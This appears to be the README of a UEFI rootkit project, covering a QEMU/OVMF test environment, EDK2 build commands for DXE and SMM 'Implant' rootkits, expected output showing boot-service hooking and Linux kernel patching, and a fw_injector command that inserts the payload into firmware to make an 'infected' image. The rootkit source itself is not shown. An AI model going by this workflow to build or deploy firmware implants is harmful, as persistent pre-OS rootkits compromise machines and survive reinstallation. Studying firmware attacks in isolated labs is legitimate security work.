# QEMU UEFI Rootkit Testing Environment

Safe, virtualized environment for testing UEFI firmware rootkits without risking real hardware.

## Quick Start

```bash
# 1. Setup environment
./run_qemu.sh setup

# 2. Run QEMU with OVMF
./run_qemu.sh run

# 3. Debug mode (with serial output)
./run_qemu.sh debug
```

## What This Does

Creates a safe QEMU virtual machine with:
- **OVMF Firmware** - Open-source UEFI implementation
- **SMM Support** - System Management Mode enabled
- **2GB RAM** - Sufficient for testing
- **Virtual Disk** - 1GB qcow2 image
- **No Real Hardware Access** - Completely isolated

## Commands

### Setup
```bash
./run_qemu.sh setup
```
- Creates OVMF variables store
- Creates virtual disk
- Downloads UEFI Shell
- Copies compiled rootkit payloads

### Run
```bash
./run_qemu.sh run
```
- Boots QEMU with OVMF
- Opens graphical window
- Serial output to terminal

### Debug Mode
```bash
./run_qemu.sh debug
```
- Enables UEFI debug messages
- Writes debug.log file
- Monitor console on port 55555
- Shows DXE driver loading

### Boot from ISO
```bash
./run_qemu.sh iso ubuntu-22.04.iso
```
- Boot Linux distribution
- Test rootkit with real OS
- Safe virtualized environment

### UEFI Shell
```bash
./run_qemu.sh shell
```
- Boot directly to UEFI Shell
- Test DXE drivers manually
- Inspect firmware variables

### Cleanup
```bash
./run_qemu.sh clean
```
- Remove all QEMU files
- Reset to fresh state

## Testing Workflow

### 1. Compile UEFI Payloads

First, build your rootkit components:

```bash
cd ../stage2_uefi_payload/edk2

# Setup EDK2 (first time only)
git submodule update --init
make -C BaseTools
source edksetup.sh

# Build DXE rootkit
build -p ImplantDxe/ImplantDxe.inf -a X64 -t GCC5 -b DEBUG

# Build SMM rootkit
build -p ImplantSmm/ImplantSmm.inf -a X64 -t GCC5 -b DEBUG
```

Outputs will be in:
- `Build/ImplantDxe/DEBUG_GCC5/X64/ImplantDxe.efi`
- `Build/ImplantSmm/DEBUG_GCC5/X64/ImplantSmm.efi`

### 2. Setup QEMU Environment

```bash
cd ../qemu
./run_qemu.sh setup
```

This will:
- Copy your compiled .efi files to `efi_boot/EFI/BOOT/`
- Download UEFI Shell
- Create virtual disk and NVRAM

### 3. Test in Debug Mode

```bash
./run_qemu.sh debug
```

Watch the terminal output for:
```
[+] UEFI Rootkit Implant Entry Point Reached
[*] Installing Boot Service hooks
[+] LoadImage() hooked
[+] ExitBootServices() hooked
```

### 4. Monitor Debug Output

Debug messages are written to:
- **Terminal**: Real-time serial output
- **debug.log**: UEFI firmware debug messages

```bash
# In another terminal, watch debug log
tail -f debug.log
```

### 5. Test with Linux

```bash
# Download a live ISO
wget https://releases.ubuntu.com/22.04/ubuntu-22.04-desktop-amd64.iso

# Boot with rootkit
./run_qemu.sh iso ubuntu-22.04-desktop-amd64.iso
```

The rootkit will:
1. Execute during DXE phase (before Linux)
2. Hook LoadImage/StartImage
3. Detect kernel loading
4. Patch kernel before OS boots

## Manual Testing

### Load DXE Driver Manually

1. Boot to UEFI Shell:
```bash
./run_qemu.sh shell
```

2. In UEFI Shell:
```
Shell> fs0:
FS0:\> cd EFI\BOOT
FS0:\EFI\BOOT\> load ImplantDxe.efi
```

3. Watch terminal for debug output

### Test SMM Rootkit

SMM rootkit requires:
- QEMU with `-machine q35,smm=on` (already enabled)
- Proper SMM initialization
- Software SMI triggers

Testing SMM:
```bash
# Run in debug mode
./run_qemu.sh debug

# In QEMU monitor (telnet to port 55555)
telnet localhost 55555
(qemu) info mtree | grep smram
```

## What You Should See

### Successful DXE Rootkit Load

```
[+] UEFI Implant Entry Point Reached
    Image Handle: 0x6F2A3C18
    System Table: 0x6EFEF018

[*] System Reconnaissance:
    Firmware Vendor: EDK II
    Firmware Revision: 0x1
    UEFI Revision: 2.7

[*] Installing comprehensive Boot Service hooks...
    [+] ExitBootServices() hooked
    [+] LoadImage() hooked
    [+] StartImage() hooked
    [+] Boot Service Table CRC updated

[*] Firmware-Level Persistence Active:
    [+] Resident in firmware flash (survives OS reinstall)
    [+] Executes before bootloader and OS
    [+] Boot service hooks installed
```

### Kernel Detection

When booting Linux:
```
[!] Kernel image detected in LoadImage()
    Kernel base: 0x1000000, size: 0x2000000

[!] CRITICAL: ExitBootServices() intercepted
    Last chance for kernel patching before OS takes over
    
[*] Attempting Linux kernel patching
    [+] Found SWAPGS at offset 0x12345
    [+] Kernel patched successfully

[*] Rootkit installed - transferring to OS
```

## Troubleshooting

### OVMF Not Found
```bash
sudo apt install ovmf
```

### QEMU Not Found
```bash
sudo apt install qemu-system-x86
```

### No Debug Output
- Check that you compiled with `-b DEBUG` not `-b RELEASE`
- Verify `gSilentMode = FALSE` in ImplantDxe.c
- Run with `./run_qemu.sh debug` not just `run`

### Rootkit Not Loading
- Check payloads copied: `ls efi_boot/EFI/BOOT/`
- Verify .efi files are not empty: `file efi_boot/EFI/BOOT/*.efi`
- Rebuild with proper EDK2 setup

### SMM Not Working
- Ensure `-machine q35,smm=on` in QEMU command
- SMM requires proper OVMF build with SMM support
- Check if OVMF was built with SMM: `strings /usr/share/OVMF/OVMF_CODE.fd | grep SMM`

## Advanced Testing

### Inject into Firmware Image

Instead of loading separately, inject into OVMF:

```bash
# Copy OVMF firmware
cp /usr/share/OVMF/OVMF_CODE.fd test_firmware.fd

# Inject rootkit (using fw_injector)
cd ../stage3_firmware_injection
./fw_injector \
    --firmware ../qemu/test_firmware.fd \
    --payload ../stage2_uefi_payload/edk2/Build/.../ImplantDxe.efi \
    --output ../qemu/infected_ovmf.fd \
    --type dxe

# Run with infected firmware
cd ../qemu
qemu-system-x86_64 \
    -drive if=pflash,format=raw,readonly=on,file=infected_ovmf.fd \
    -drive if=pflash,format=raw,file=OVMF_VARS.fd \
    -m 2048
```

### GDB Debugging

Debug UEFI code with GDB:

```bash
# Start QEMU with GDB server
qemu-system-x86_64 \
    -s -S \
    -drive if=pflash,format=raw,readonly=on,file=/usr/share/OVMF/OVMF_CODE.fd \
    -m 2048

# In another terminal
gdb
(gdb) target remote localhost:1234
(gdb) break ImplantEntryPoint
(gdb) continue
```

## Files Created

- `OVMF_VARS.fd` - UEFI variables store (NVRAM)
- `test_disk.qcow2` - Virtual hard disk (1GB)
- `efi_boot/` - FAT filesystem for EFI payloads
- `Shell.efi` - UEFI Shell binary
- `debug.log` - UEFI firmware debug output

## Safety Notes

✅ **Safe Operations:**
- All testing is virtualized
- No real hardware access
- No permanent modifications
- Easy to reset with `./run_qemu.sh clean`

✅ **Learning Value:**
- Test rootkit behavior safely
- Understand UEFI boot process
- Debug DXE drivers
- Analyze kernel patching

✅ **No Risk:**
- Cannot brick your computer
- Cannot corrupt real firmware
- Cannot affect host system
- Completely isolated

## Next Steps

1. **Test DXE Rootkit**: Boot QEMU and watch debug output
2. **Test with Linux**: Boot Ubuntu ISO and observe kernel patching
3. **Modify Rootkit**: Edit ImplantDxe.c, recompile, test changes
4. **Learn UEFI**: Experiment with UEFI Shell commands
5. **Inject into Firmware**: Use fw_injector to create infected OVMF

## References

- QEMU: https://www.qemu.org/docs/master/
- OVMF: https://github.com/tianocore/edk2/tree/master/OvmfPkg
- EDK2: https://github.com/tianocore/edk2
- UEFI Specification: https://uefi.org/specifications

---

**Have fun learning firmware security in a safe environment!** 🎉
